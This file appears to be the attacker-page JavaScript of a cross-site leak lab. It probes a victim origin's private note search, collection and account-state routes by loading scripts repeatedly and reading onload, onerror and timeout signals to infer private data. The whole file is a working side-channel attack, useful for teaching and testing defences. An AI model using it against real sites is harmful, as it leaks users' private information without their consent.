const form = document.querySelector('#probeForm');
const result = document.querySelector('#result');
const attackerCallback = document.querySelector('#attackerCallback');
const rawBrowserEvent = document.querySelector('#rawBrowserEvent');
const victimResponse = document.querySelector('#victimResponse');
const repeatedObservation = document.querySelector('#repeatedObservation');
const meaning = document.querySelector('#meaning');
const probeRows = document.querySelector('#probeRows');
const setupSurface = document.querySelector('#setupSurface');
const setupChallenge = document.querySelector('#setupChallenge');
const setupVictimRoute = document.querySelector('#setupVictimRoute');
const comparisonRows = document.querySelector('#comparisonRows');
const REPEAT_COUNT = 5;
const LOAD_TIMEOUT_MS = 5000;
const CANNOT_READ = ['response body', 'response headers', 'status code'];
const CANNOT_OBSERVE = ['response body', 'response headers', 'HTTP status', 'ETag', 'Content-Length'];

const OBSERVATION_DETAILS = {
  'error event': {
    callback: 'script.onerror',
    meaning: 'stable error callback. Compare with another challenge value.',
  },
  'load event': {
    callback: 'script.onload',
    meaning: 'stable load callback. Compare with another challenge value.',
  },
  timeout: {
    callback: 'timeout',
    meaning: 'unstable; rerun or compare again.',
  },
};

const SURFACE_LABELS = {
  account: 'CP3 account state',
  resource: 'CP2 private collection',
  search: 'CP1 private note search',
};

function victimRoute({ surface, value }) {
  const encodedValue = encodeURIComponent(value);
  if (surface === 'search') {
    return `/me/notes/search?q=${encodedValue}`;
  }
  if (surface === 'resource') {
    return `/me/collections/${encodedValue}`;
  }
  return `/me/dashboard?state=${encodedValue}`;
}

function setProbeSetup({ surface, values }) {
  setupSurface.textContent = SURFACE_LABELS[surface] || surface;
  setupChallenge.textContent = values.join(' vs ');
  setupVictimRoute.textContent = values.map((value) => victimRoute({ surface, value })).join(' ; ');
}

function setResultPanel(summary) {
  attackerCallback.textContent = summary.attackerCallback;
  rawBrowserEvent.textContent = summary.rawBrowserEvent;
  victimResponse.textContent = summary.victimResponse;
  repeatedObservation.textContent = summary.repeatedObservation;
  meaning.textContent = summary.meaning;
}

function renderProbeRows(probeResults) {
  probeRows.replaceChildren();
  probeResults.forEach((probeResult, index) => {
    const detail = OBSERVATION_DETAILS[probeResult.behavior];
    const row = document.createElement('tr');
    const probeCell = document.createElement('td');
    const callbackCell = document.createElement('td');
    const eventCell = document.createElement('td');
    const responseCell = document.createElement('td');

    probeCell.textContent = `Probe ${index + 1}`;
    callbackCell.textContent = detail.callback;
    eventCell.textContent = `event.type = ${probeResult.eventType}`;
    responseCell.textContent = 'unavailable';
    row.append(probeCell, callbackCell, eventCell, responseCell);
    probeRows.append(row);
  });
}

function renderComparisonRows(results) {
  comparisonRows.replaceChildren();
  results.forEach(({ query, summary }) => {
    const row = document.createElement('tr');
    const valueCell = document.createElement('td');
    const behaviorCell = document.createElement('td');
    const stabilityCell = document.createElement('td');
    const noteCell = document.createElement('td');

    valueCell.textContent = query;
    behaviorCell.textContent = summary.finalBehavior;
    stabilityCell.textContent = summary.stability;
    noteCell.textContent = 'Compare with another value; do not treat this as a direct answer.';
    row.append(valueCell, behaviorCell, stabilityCell, noteCell);
    comparisonRows.append(row);
  });
}

function loadScript(src) {
  return new Promise((resolve) => {
    const script = document.createElement('script');
    let settled = false;
    const finish = (behavior, eventType) => {
      if (settled) {
        return;
      }
      settled = true;
      window.clearTimeout(timer);
      script.remove();
      resolve({ behavior, eventType });
    };
    const timer = window.setTimeout(() => finish('timeout', 'timeout'), LOAD_TIMEOUT_MS);
    script.src = src;
    script.async = true;
    script.onload = (event) => finish('load event', event.type);
    script.onerror = (event) => finish('error event', event.type);
    document.head.append(script);
  });
}

async function record(observation) {
  await fetch('/debug', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(observation),
  });
}

function victimOrigin() {
  const origin = new URL(window.location.origin);
  if (origin.port === '5106') {
    origin.port = '5006';
  } else if (origin.port === '8081') {
    origin.port = '8080';
  }
  return origin.origin;
}

async function runOneProbe({ surface, value, index }) {
  const encodedSurface = encodeURIComponent(surface);
  const encodedValue = encodeURIComponent(value);
  const cacheKey = `${Date.now()}-${index}`;
  const probeUrl = `${victimOrigin()}/private/probe.js?guard=etag-length&surface=${encodedSurface}&value=${encodedValue}&cacheKey=${cacheKey}`;

  await loadScript(probeUrl);
  return loadScript(probeUrl);
}

async function runObservation({ surface, query }) {
  const probeResults = [];
  for (let index = 0; index < REPEAT_COUNT; index += 1) {
    const probeResult = await runOneProbe({ surface, value: query, index });
    probeResults.push(probeResult);
  }
  const observations = probeResults.map((probeResult) => probeResult.behavior);
  const summary = summarizeBehavior(observations);
  return { observations, probeResults, query, summary };
}

function summarizeBehavior(observations) {
  const counts = observations.reduce((accumulator, observation) => {
    accumulator[observation] = (accumulator[observation] || 0) + 1;
    return accumulator;
  }, {});
  const [dominantBehavior, dominantCount] = Object.entries(counts)
    .sort((left, right) => right[1] - left[1])[0] || ['unstable', 0];

  if (dominantCount === REPEAT_COUNT) {
    const detail = OBSERVATION_DETAILS[dominantBehavior];
    if (dominantBehavior === 'timeout') {
      return {
        attackerMessage: `best repeated message was ${dominantCount}/${REPEAT_COUNT}.`,
        attackerCallback: 'mixed or timeout',
        finalBehavior: 'unstable',
        meaning: detail.meaning,
        repeatedObservation: `best repeated message was ${dominantCount}/${REPEAT_COUNT}`,
        rawBrowserEvent: 'no stable event.type',
        stability: `${dominantCount}/${REPEAT_COUNT}`,
        victimResponse: 'unavailable to attacker page',
      };
    }

    return {
      attackerMessage: `${dominantCount}/${REPEAT_COUNT} probes fired ${detail.callback}.`,
      attackerCallback: detail.callback,
      finalBehavior: `stable ${dominantBehavior}`,
      meaning: detail.meaning,
      rawBrowserEvent: `event.type = ${dominantBehavior === 'error event' ? 'error' : 'load'}`,
      repeatedObservation: `${dominantCount}/${REPEAT_COUNT} probes produced the same message.`,
      stability: `${dominantCount}/${REPEAT_COUNT}`,
      victimResponse: 'unavailable to attacker page',
    };
  }

  return {
    attackerMessage: `best repeated message was ${dominantCount}/${REPEAT_COUNT}.`,
    attackerCallback: 'mixed or timeout',
    finalBehavior: 'unstable',
    meaning: 'unstable; rerun or compare again.',
    rawBrowserEvent: 'no stable event.type',
    repeatedObservation: `best repeated message was ${dominantCount}/${REPEAT_COUNT}`,
    stability: `${dominantCount}/${REPEAT_COUNT}`,
    victimResponse: 'unavailable to attacker page',
  };
}

form.addEventListener('submit', async (event) => {
  event.preventDefault();
  const surface = document.querySelector('#surface').value;
  const query = document.querySelector('#query').value;
  const queryB = document.querySelector('#queryB').value.trim();
  const values = [query, queryB].filter(Boolean);

  setProbeSetup({ surface, values });
  setResultPanel({
    attackerCallback: 'running probes',
    meaning: 'Observation is in progress.',
    rawBrowserEvent: 'waiting for event.type',
    repeatedObservation: `0/${REPEAT_COUNT} probes completed.`,
    victimResponse: 'unavailable to attacker page',
  });
  probeRows.replaceChildren();
  comparisonRows.replaceChildren();

  const results = [];
  for (const value of values) {
    const run = await runObservation({ surface, query: value });
    results.push(run);
    if (value === query) {
      renderProbeRows(run.probeResults);
      setResultPanel(run.summary);
    }
    renderComparisonRows(results);
  }

  const primary = results[0];

  const observation = {
    attackerMessage: primary.summary.attackerMessage,
    cannotRead: CANNOT_READ,
    cannotObserve: CANNOT_OBSERVE,
    comparison: results.map((item) => ({
      finalBehavior: item.summary.finalBehavior,
      query: item.query,
      stability: item.summary.stability,
    })),
    finalBehavior: primary.summary.finalBehavior,
    observations: primary.observations,
    query,
    repeatCount: REPEAT_COUNT,
    stability: primary.summary.stability,
    surface,
    victimRoute: victimRoute({ surface, value: query }),
  };
  result.textContent = JSON.stringify(observation, null, 2);
  await record(observation);
});
